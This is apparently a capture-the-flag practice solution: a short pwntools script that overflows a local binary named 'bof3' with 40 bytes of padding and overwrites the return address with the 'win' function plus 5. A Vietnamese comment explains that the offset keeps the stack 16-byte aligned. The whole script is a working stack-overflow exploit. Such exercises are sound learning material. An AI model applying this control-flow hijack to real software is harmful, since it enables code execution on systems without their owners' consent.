from pwn import *

p = process('./bof3')
exe = ELF("./bof3")
payload = b'A'*40
payload += p64(exe.sym['win'] + 5) 
#ở đây phải cộng thêm 5 vì khi cộng ta có thể nhảy thẳng vào hàm win mà địa chỉ stack không bị thay đổi, nếu không cộng 5 thì sẽ bị lỗi do địa chỉ stack không chia hết được cho 16  

p.sendafter(b'> ', payload)
p.interactive()